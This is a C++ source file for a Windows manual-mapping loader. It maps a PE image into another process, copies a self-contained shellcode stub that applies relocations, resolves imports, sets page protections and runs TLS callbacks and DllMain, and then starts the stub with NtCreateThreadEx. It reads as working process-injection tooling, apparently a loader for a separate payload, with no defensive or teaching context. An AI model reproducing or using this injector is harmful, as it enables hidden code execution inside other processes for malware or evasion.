// ============================================================
// manual_mapper.cpp — loader-only (never linked into payload)
// ============================================================
#include "manual_mapper.hpp"
#include <windows.h>
#include <cstring>

namespace mm {

#pragma pack(push, 1)
struct DOS_HEADER   { uint16_t e_magic; uint8_t pad[58]; int32_t e_lfanew; };
struct FILE_HEADER  { uint16_t Machine, NumSect; uint32_t TDS, PST, PST2;
                      uint16_t SzOpt, Char; };
struct DATA_DIR     { uint32_t VA, Size; };
struct OPT_HEADER64 {
    uint16_t Magic; uint8_t Maj, Min; uint32_t SzCode, SzInit, SzUninit;
    uint32_t EntryRVA, BaseCode; uint64_t ImageBase;
    uint32_t SectAlign, FileAlign;
    uint16_t OSMaj, OSMin, ImgMaj, ImgMin, SubMaj, SubMin;
    uint32_t Win32Ver, SzImage, SzHdr, Checksum;
    uint16_t Subsys, DllChar;
    uint64_t SzStkRsv, SzStkCmt, SzHpRsv, SzHpCmt;
    uint32_t LoaderFlags, NumRVA;
    DATA_DIR Dir[16];
};
struct NT_HEADERS64 { uint32_t Sig; FILE_HEADER Fh; OPT_HEADER64 Oh; };
struct SECT_HEADER  { char Name[8]; uint32_t VSize, VAddr, RSize, RPtr,
                      RelocPtr, LnPtr; uint16_t NRel, NLn; uint32_t Char; };
struct BASE_RELOC   { uint32_t VA, Size; };
struct IMPORT_DESC  { uint32_t OFT, TDS, Fwd, Name, FT; };
#pragma pack(pop)

enum { DIR_IMPORT=1, DIR_BASERELOC=5, DIR_TLS=9 };
enum { IMAGE_ORDINAL_FLAG64 = 0x8000000000000000ULL };

struct LoaderData {
    uint8_t*          base;
    NT_HEADERS64*     nt;
    decltype(&LoadLibraryA)  pLoadLibraryA;
    decltype(&GetProcAddress) pGetProcAddress;
    decltype(&NtProtectVirtualMemory) pNtProtect;
    void*             hSelf;
    uint32_t          dll_process_attach;
};

using DllMainFn = int(__stdcall*)(void*, uint32_t, void*);

#pragma section(".stub", read, execute)
__declspec(allocate(".stub"))
extern "C" uint32_t __stdcall shellcode_stub(LoaderData* d) {
    uint8_t* base = d->base;
    auto*    nt   = d->nt;
    int64_t  delta = (int64_t)base - (int64_t)nt->Oh.ImageBase;
    if (delta && nt->Oh.Dir[DIR_BASERELOC].Size) {
        auto* r = (BASE_RELOC*)(base + nt->Oh.Dir[DIR_BASERELOC].VA);
        auto  end = (uint8_t*)r + nt->Oh.Dir[DIR_BASERELOC].Size;
        while ((uint8_t*)r < end && r->Size) {
            uint32_t n = (r->Size - sizeof(BASE_RELOC)) / 2;
            auto*    e = (uint16_t*)(r + 1);
            for (uint32_t i = 0; i < n; ++i) {
                uint16_t type = e[i] >> 12, off = e[i] & 0xFFF;
                if (type == 10 /*DIR64*/)
                    *(uint64_t*)(base + r->VA + off) += (uint64_t)delta;
            }
            r = (BASE_RELOC*)((uint8_t*)r + r->Size);
        }
    }
    if (nt->Oh.Dir[DIR_IMPORT].Size) {
        auto* imp = (IMPORT_DESC*)(base + nt->Oh.Dir[DIR_IMPORT].VA);
        for (; imp->Name; ++imp) {
            const char* mod = (const char*)(base + imp->Name);
            auto  h = d->pLoadLibraryA(mod);
            auto* oft = (uint64_t*)(base + (imp->OFT ? imp->OFT : imp->FT));
            auto* ft  = (uint64_t*)(base + imp->FT);
            for (; *oft; ++oft, ++ft) {
                if (*oft & IMAGE_ORDINAL_FLAG64)
                    *ft = (uint64_t)d->pGetProcAddress(h, (const char*)(*oft & 0xFFFF));
                else {
                    auto* by = (const char*)(base + (uint32_t)*oft) + 2;
                    *ft = (uint64_t)d->pGetProcAddress(h, by);
                }
            }
        }
    }
    auto* sh = (SECT_HEADER*)((uint8_t*)nt + sizeof(uint32_t)
                              + sizeof(FILE_HEADER) + nt->Fh.SzOpt);
    for (uint16_t i = 0; i < nt->Fh.NumSect; ++i) {
        uint32_t p = PAGE_R;
        bool r = sh[i].Char & 0x40000000, w = sh[i].Char & 0x80000000,
             x = sh[i].Char & 0x20000000;
        if      (x && w) p = PAGE_RWX;
        else if (x)      p = PAGE_RX;
        else if (w)      p = PAGE_RW;
        void*  a = base + sh[i].VAddr;
        size_t s = sh[i].VSize;
        uint32_t old = 0;
        d->pNtProtect((void*)-1, &a, &s, p, &old);
    }
    if (nt->Oh.Dir[DIR_TLS].Size) {
        auto* t = (uint64_t*)(base + nt->Oh.Dir[DIR_TLS].VA);
        auto* cb = (void(**)(void*, uint32_t, void*))t[4];
        for (; cb && *cb; ++cb) (*cb)(base, d->dll_process_attach, nullptr);
    }
    auto entry = (DllMainFn)(base + nt->Oh.EntryRVA);
    return entry(base, d->dll_process_attach, nullptr);
}

MappedImage map(void* target, std::span<const uint8_t> img) {
    MappedImage out{};
    if (img.size() < sizeof(DOS_HEADER)) return out;
    auto* dos = (const DOS_HEADER*)img.data();
    if (dos->e_magic != 0x5A4D) return out;
    auto* nt  = (const NT_HEADERS64*)(img.data() + dos->e_lfanew);
    if (nt->Sig != 0x00004550) return out;

    void* rbase = nullptr; size_t rsz = nt->Oh.SzImage;
    if (NtAllocateVirtualMemory(target, &rbase, 0, &rsz,
        MEM_COMMIT|MEM_RESERVE, PAGE_RW) != STATUS_SUCCESS) return out;

    size_t wrote = 0;
    NtWriteVirtualMemory(target, rbase, img.data(), nt->Oh.SzHdr, &wrote);
    auto* sh = (const SECT_HEADER*)((const uint8_t*)nt + sizeof(uint32_t)
                                    + sizeof(FILE_HEADER) + nt->Fh.SzOpt);
    for (uint16_t i = 0; i < nt->Fh.NumSect; ++i) {
        if (!sh[i].RSize) continue;
        NtWriteVirtualMemory(target, (uint8_t*)rbase + sh[i].VAddr,
                             img.data() + sh[i].RPtr, sh[i].RSize, &wrote);
    }

    void*  rd_alloc = nullptr; size_t rd_sz = 0x1000;
    NtAllocateVirtualMemory(target, &rd_alloc, 0, &rd_sz,
                            MEM_COMMIT|MEM_RESERVE, PAGE_RW);

    LoaderData ld{};
    ld.base                = (uint8_t*)rbase;
    ld.nt                  = (NT_HEADERS64*)((uint8_t*)rbase + dos->e_lfanew);
    HMODULE k32            = GetModuleHandleW(L"kernel32.dll");
    HMODULE ntd            = GetModuleHandleW(L"ntdll.dll");
    ld.pLoadLibraryA       = (decltype(ld.pLoadLibraryA))GetProcAddress(k32, "LoadLibraryA");
    ld.pGetProcAddress     = (decltype(ld.pGetProcAddress))GetProcAddress(k32, "GetProcAddress");
    ld.pNtProtect          = (decltype(ld.pNtProtect))GetProcAddress(ntd, "NtProtectVirtualMemory");
    ld.dll_process_attach  = 1;
    NtWriteVirtualMemory(target, rd_alloc, &ld, sizeof(ld), &wrote);

    // Read the .stub section's true length from OUR image so we blit
    // exactly what the linker placed there — no size guessing.
    HMODULE self = GetModuleHandleW(nullptr);
    auto*   sdos = (DOS_HEADER*)self;
    auto*   snt  = (NT_HEADERS64*)((uint8_t*)self + sdos->e_lfanew);
    auto*   ssh  = (SECT_HEADER*)((uint8_t*)snt + sizeof(uint32_t)
                                  + sizeof(FILE_HEADER) + snt->Fh.SzOpt);
    const uint8_t* sc_src = nullptr;
    size_t         sc_len = 0;
    for (uint16_t i = 0; i < snt->Fh.NumSect; ++i) {
        if (std::memcmp(ssh[i].Name, ".stub", 5) == 0) {
            sc_src = (const uint8_t*)self + ssh[i].VAddr;
            sc_len = ssh[i].VSize;
            break;
        }
    }
    if (!sc_src || !sc_len) {
        NtFreeVirtualMemory(target, &rbase, &rsz, MEM_RELEASE);
        return out;
    }

    void*   rsc = nullptr; size_t rsc_sz = sc_len;
    NtAllocateVirtualMemory(target, &rsc, 0, &rsc_sz,
                            MEM_COMMIT|MEM_RESERVE, PAGE_RW);
    NtWriteVirtualMemory(target, rsc, sc_src, sc_len, &wrote);
    uint32_t oldp = 0; void* rsc_p = rsc; size_t rsc_ps = sc_len;
    NtProtectVirtualMemory(target, &rsc_p, &rsc_ps, PAGE_RX, &oldp);

    void* th = nullptr;
    if (NtCreateThreadEx(&th, 0x1FFFFF, nullptr, target, rsc, rd_alloc,
                         0, 0, 0, 0, nullptr) != STATUS_SUCCESS) {
        NtFreeVirtualMemory(target, &rbase, &rsz, MEM_RELEASE);
        return out;
    }

    out.remote_base   = rbase;
    out.image_size    = nt->Oh.SzImage;
    out.remote_entry  = (uint8_t*)rbase + nt->Oh.EntryRVA;
    out.remote_thread = th;
    return out;
}

} // namespace mm
